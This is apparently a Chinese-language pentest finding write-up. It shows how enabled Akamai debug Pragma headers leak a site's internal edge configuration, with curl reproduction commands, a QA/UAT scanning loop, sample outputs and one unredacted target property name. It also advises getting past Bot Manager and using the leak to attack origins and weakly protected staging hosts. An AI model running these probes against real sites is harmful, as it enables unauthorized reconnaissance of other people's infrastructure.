# Akamai 调试 pragma 未关闭 → 匿名读取属性内部配置

## 原理
Akamai 提供排障用 pragma 请求头；属主可在 Property Manager 中关闭，或用 IP/来源白名单限制。
未关闭时，任何人（无需 Cookie/Token）带下列头即可让边缘在响应头回吐 `x-akamai-session-info`：

    Pragma: akamai-x-get-extracted-values, akamai-x-get-request-id, akamai-x-cache-on

`akamai-x-get-extracted-values` 是主开关（回吐 session-info），另两个分别兑现 `x-akamai-request-id`、`x-cache`。

## 复现（curl）

```bash
T=https://<TARGET>
P=/                      # 换成任意业务路径，带 query 更好

# 0) 基线：不带 pragma，应为 0 条 session-info
curl -sk --noproxy '*' -D base.hdr -o /dev/null "$T$P"
grep -ci 'x-akamai-session-info' base.hdr    # 期望 0

# 1) 带 pragma
curl -sk --noproxy '*' -D hdr.txt -o body.bin \
  -H 'Pragma: akamai-x-get-extracted-values, akamai-x-get-request-id, akamai-x-cache-on' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  "$T$P"
grep -ci 'x-akamai-session-info' hdr.txt     # ≥1 即命中（实测 75 条）

# 2) 抽取关键字段
grep -i 'x-akamai-session-info' hdr.txt | sed 's/.*name=//' | sort -u
grep -iE 'AKA_PM_PROPERTY_NAME|AKA_PM_PROPERTY_VERSION|AKA_PM_FWD_URL|AKA_PM_TD_MAP_PREFIX|WAF_CSI_1_DLR_HOSTNAME|GFA_IMPL_DATASTREAM|ASE_PB_|SEC_URL_DOMAIN' hdr.txt
```

## 实测样例（脱敏保留结构）

无 pragma：`HTTP/2 200`，body 129B，**0** 条 `x-akamai-session-info`。

带 pragma：`HTTP/2 200`，body 不变，**75 条** `x-akamai-session-info`，其中：

```
name=AKA_PM_PROPERTY_NAME;     value=<属性名>
name=AKA_PM_PROPERTY_VERSION;  value=24
name=AKA_PM_FWD_URL;           value=/domains
name=AKA_PM_TD_MAP_PREFIX;     value=ch2
name=WAF_CSI_1_DLR_HOSTNAME;   value=waf-csi1.dlr.edgesuite.net
name=GFA_IMPL_DATASTREAM_LOGGING_STREAM_IDS; value=71334
name=ASE_PB_EXCEPTIONS_VAR;    value=ASE_PB_COND_124530
name=SEC_URL_DOMAIN;           value=<站点域>
x-akamai-request-id: 32eec195.ec3c41b6
x-cache: TCP_MISS from a23-36-230-68...
```

带 query 的请求（`/api/v2/domains?country=cn&userId=zz-...`）：
`AKA_PM_FWD_URL=/api/v2/domains?country=cn&userId=zz-...` 与请求行**逐字一致**
→ 说明该属性不做路径重写，边缘→源站的映射可直读，可用于核对缓存键与路由。

同族第二个域名发同一请求，返回**相同的** AKA_PM_PROPERTY_NAME / VERSION
→ 两个站点共用一套属性（一套规则覆盖多域名），规则推断与后续入口探测可复用。

## 判据
1. 无 pragma 基线 0 条；
2. 带 pragma 出现 `x-akamai-session-info`，重复 3 次条数稳定（实测 3/3 均 75 条）；
3. 状态码/响应体与基线一致 —— 只加调试头，业务行为未变。

## 能拿到什么、怎么用
- **属性名 + 版本**：判断目标是否与已知/同族站点共用配置，v24 这类版本号可用于比对公开配置基线。
- **AKA_PM_FWD_URL**：边缘真实回源路径（含 query）。没有重写时等于请求行，可确认“边缘不改写”；有重写时可暴露内部路由前缀。
- **WAF_CSI_1_DLR_HOSTNAME / ASE_PB_COND_***：WAF 与 ASE 防护节点/条件 ID，用来判断命中规则归属，别把 WAF 403 误当成源站行为。
- **DataStream STREAM_IDS + 采样率**：日志侧留存情况，影响“到底有没有人看到”的判断。
- **SEC_URL_DOMAIN / TD map 前缀**：属性与站点绑定关系、分流结构。

## 失败常见原因
- 目标不是 Akamai：先看 CNAME（edgesuite/edgekey/akamai.net）与 `Server: AkamaiGHost`；
- 属性已禁用 debug pragma 或仅对 Akamai 支持 IP 开放 → 200 但 0 条；
- 中间有 nginx/自建 CDN 吞掉 `Pragma`；
- 本地有 HTTP 代理，按 Host 分流返回代理页/改回包 → 假阴性，必须 `--noproxy '*'`；
- Bot Manager 先 403：换真实浏览器 UA / 预热 `_abck`、`bm_sz` Cookie 再发。

## 定级
只读、无副作用、无需凭据，泄露的是边缘内部配置而非用户数据 → low。价值在 recon：拿到回源 URL / 属性版本 / WAF 与日志归属后，再去打源站与规则边界。

---

# 同属性第二类 pragma：cache-key 族（finding#605 实测补充）

## 原理
同一 Akamai 属性（同上，属性名 ping.zfx.com v24）未关闭的 pragma 不止 session-info 一族。
以下三个 pragma 同样匿名兑现，各自只回显自己的头：

| Pragma | 回显响应头 | 泄露内容 |
|---|---|---|
| `akamai-x-get-cache-key` | `x-cache-key`、`x-cache-key-extended-internal-use-only` | 缓存键组成、CP code、property 标识、vcd |
| `akamai-x-get-true-cache-key` | `x-true-cache-key` | 完整 true cache key（query 原样在内） |
| `akamai-x-get-client-ip` | `x-akamai-pragma-client-ip` | 边缘所见客户端 IP（可 IPv6 双写） |

`x-cache-key` 形如 `S/D/<CP code>/<property 标识>/000/<host>/`，
`x-cache-key-extended-internal-use-only` 追加 `vcd=<版本号>`；`x-true-cache-key` 形如
`/D/000/<host>/<path>?<query> vcd=<版本号>`。

## 复现

```bash
# 基线
curl -sk --noproxy '*' -D base.hdr -o /dev/null 'https://<TARGET>/'
grep -ciE 'x-cache-key|x-true-cache-key|x-akamai-pragma-client-ip' base.hdr   # 期望 0

# cache-key（CP code / property 标识 / vcd）
curl -sk --noproxy '*' -D k1.hdr -o /dev/null \
  -H 'Pragma: akamai-x-get-cache-key' 'https://<TARGET>/'
grep -i 'x-cache-key' k1.hdr

# true-cache-key（完整键，含 query；用一个随机 query 值自证其入键）
curl -sk --noproxy '*' -D k2.hdr -o /dev/null \
  -H 'Pragma: akamai-x-get-true-cache-key' \
  'https://<TARGET>/<api path>?country=cn&userId=dbgprobe-<rand>'
grep -i 'x-true-cache-key' k2.hdr

# 客户端 IP
curl -sk --noproxy '*' -D k3.hdr -o /dev/null \
  -H 'Pragma: akamai-x-get-client-ip' 'https://<TARGET>/'
grep -i 'x-akamai-pragma-client-ip' k3.hdr
```

## 实测样例（脱敏保留结构）

- `Pragma: akamai-x-get-cache-key` @ 首页 → 200，新增
  `x-cache-key: S/D/1166/1605657/000/<host>/`、
  `x-cache-key-extended-internal-use-only: S/D/1166/1605657/000/<host>/ vcd=18904`
- `Pragma: akamai-x-get-true-cache-key` @ `/api/v2/domains?country=cn&userId=dbgprobe-<rand>` →
  `x-true-cache-key: /D/000/<host>/api/v2/domains?country=cn&userId=dbgprobe-<rand> vcd=18904`
  （2/2 轮一致，query 原样入键）
- `Pragma: akamai-x-get-client-ip` @ 首页 →
  `x-akamai-pragma-client-ip: <执行机出口 IPv6>, <执行机出口 IPv6>`（2/2 轮一致）
- 同 URL 无 pragma 基线：上述三类头 0 条
- 追加 `-H 'X-Probe-Var: abc123' -H 'Cookie: probe=zzz'` 后 `x-cache-key` **完全不变**
  → 自定义请求头与 Cookie 不入键

## 这组结果怎么用
1. **确认缓存键构成**：query 在 true-cache-key 中原样出现 = query 入键 → query 型缓存投毒/欺骗在该属性上不可行。
2. **确认 unkeyed 输入**：改自定义头/Cookie 不改变 key，只说明它们不入键；**是否可用于污染要看它们是否同时影响响应体**，两者都满足才是投毒面。本例未观察到响应体随之变化，故无可用未入键输入。
3. **内部标识**：CP code / property 标识 / vcd 可与其他 pragma 得到的属性名/版本、回源 URL、WAF DLR 主机、DataStream ID 合并，勾勒该属性的内部结构与版本基线。
4. **边界**：只泄露配置与规则，不直接给出凭据或内网主机 → low；主要是 recon 与后续入口探测线索。

## 阴性对照（重要，防止过度判定）
同一属性上以下 pragma **均未兑现**，响应头集合与响应体 sha256 与基线完全一致：
`akamai-x-ew-debug`、`akamai-x-ew-debug-subs`、`akamai-x-ew-debug-rp`、`akamai-x-ew-debug-rule`、
`akamai-x-feo-trace`、`akamai-x-get-trace-info`、`akamai-x-check-token`（7 个端点验证）。
→ 结论必须按 pragma 逐个陈述，不能写成“Akamai 调试全开”。

## 失败常见原因
同上一节；另注意：一次请求只兑现对应 pragma，想一次看全可以把多个 pragma 用逗号合并，
但个别组合会被边缘丢弃，逐条单发最可靠；客户端 IP 头回显的是边缘所见来源，走代理会看到代理 IP。

---

# 第三组：QA/UAT 备用环境同族属性差分（finding#649 实测补充）

## 场景
同一主体为生产准备的 QA/UAT 备用环境（`red.qa`、`red-v2.qa`、`red.uat`、`red-v2.uat`）沿用生产同一套 Akamai 配置族，
调试 pragma 同样未关闭。**关键：这些主机返回 403/503 不代表 pragma 失效 —— 边缘错误页的响应头照样带 session-info。**

## 复现（一次扫全环境）

```bash
BASE=<主域>
for h in red.qa red-v2.qa red.uat red-v2.uat; do
  echo "=== $h"
  curl -sk --noproxy '*' -D - -o /dev/null --max-time 15 \
    -H 'Pragma: akamai-x-get-extracted-values' "https://$h.$BASE/" \
    | grep -iE '^HTTP|AKA_PM_PROPERTY_NAME|AKA_PM_PROPERTY_VERSION|ASE_PBOX_ACTION|ASE_PB_EXCEPTIONS_VAR|WAF_CSI_1_DLR_HOSTNAME|AKA_PM_TD_MAP_PREFIX'
  curl -sk --noproxy '*' -D - -o /dev/null --max-time 15 \
    -H 'Pragma: akamai-x-get-cache-key' "https://$h.$BASE/" \
    | grep -i 'x-cache-key'
done
```

## 实测样例（结构保留，域名泛化）

| 环境 | HTTP | session-info 条数 | AKA_PM_PROPERTY_NAME | VERSION | x-cache-key |
|---|---|---|---|---|---|
| red.qa | 403 | 53 | ping.qa.<主域> | 13 | S/D/1346/1594683/000/red.qa.<主域>/?akamai-transform=9 |
| red-v2.qa | 403 | 53 | 与 red.qa 共用 | 13 | S/D/1346/1594683/000/red-v2.qa.<主域>/?akamai-transform=9 |
| red.uat | 503 | 71 | ping.uat.<主域> | 18 | S/D/44/1594651/000/red.uat.<主域>/ |
| red-v2.uat | 503 | 71 | 与 red.uat 共用 | 18 | S/D/44/1594651/000/red-v2.uat.<主域>/ |
| 生产 | 200 | 75 | ping.<主域> | 24 | S/D/1166/1605657/000/… |

QA/UAT 均回 `ASE_PBOX_ACTION=deny`、`ASE_PB_EXCEPTIONS_VAR=ASE_PB_COND_<n>`（各环境条件 ID 不同）、
`WAF_CSI_1_DLR_HOSTNAME=waf-csi1.dlr.edgesuite.net`、`AKA_PM_TD_MAP_PREFIX=ch2`；
两个 UAT 另回 `RO_VERSION`、`MCH_ESSL_*`；`x-cache-key-extended-internal-use-only` 三个环境均 `vcd=18904`。

## 判据
1. 同一主机无 pragma 基线：0 条 `x-akamai-session-info` / `x-cache-key`；
2. 带 pragma 后即使状态码 403/503，响应头出现数十条 session-info，重复 2–3 轮条数一致；
3. 不同环境 `AKA_PM_PROPERTY_NAME` / `VERSION` / CP code 各不相同 → 判定为三条独立属性，而非同一属性多域名绑定。

## 怎么用（本条最大增量）
- **环境映射**：`ping.<env>.<域>` 命名 + 各自 VERSION/CP code/property ID 可直接推断主体的环境清单（prod/qa/uat、v1/v2）
  与部署批次；版本号差（24/18/13）表示配置代际。
- **找运维面**：QA/UAT 通常鉴权更弱、调试入口更多；先列出其主机名，再对 QA/UAT 做目录/接口探测。
- **避免误判**：`403/503 + Reference #` 是 Akamai 边缘错误页，不是源站；`ASE_PBOX_ACTION=deny` 说明命中的是 ASE 拦截规则，
  不等于源站不可达。边缘行为与源站行为必须分开记录。
- **同族确认**：v1/v2 共用同一 property/CP code → 同属性多域名绑定，不必重复评估。

## 失败常见原因
同前两节；额外：备用环境可能只在内网/白名单可达（先 `dig` 确认 CNAME 是否指向 edgesuite/edgekey）；
部分环境先被 Bot Manager 拦，需要真实浏览器 UA。

---

# 附：逐条复现命令（本次复核实际使用，脱敏）

```bash
# QA / UAT 差分，各 1 条命令看全属性/版本/安全策略
for h in red.qa red-v2.qa red.uat red-v2.uat; do
  echo "=== $h"
  curl -sk --noproxy '*' -D - -o /dev/null --max-time 15 \
    -H 'Pragma: akamai-x-get-extracted-values' "https://$h.<主域>/" \
    | grep -iE '^HTTP|AKA_PM_PROPERTY_NAME|AKA_PM_PROPERTY_VERSION|ASE_|WAF_CSI_1_DLR_HOSTNAME|TD_MAP_PREFIX'
  curl -sk --noproxy '*' -D - -o /dev/null --max-time 15 \
    -H 'Pragma: akamai-x-get-cache-key' "https://$h.<主域>/" | grep -i 'x-cache-key'
done
```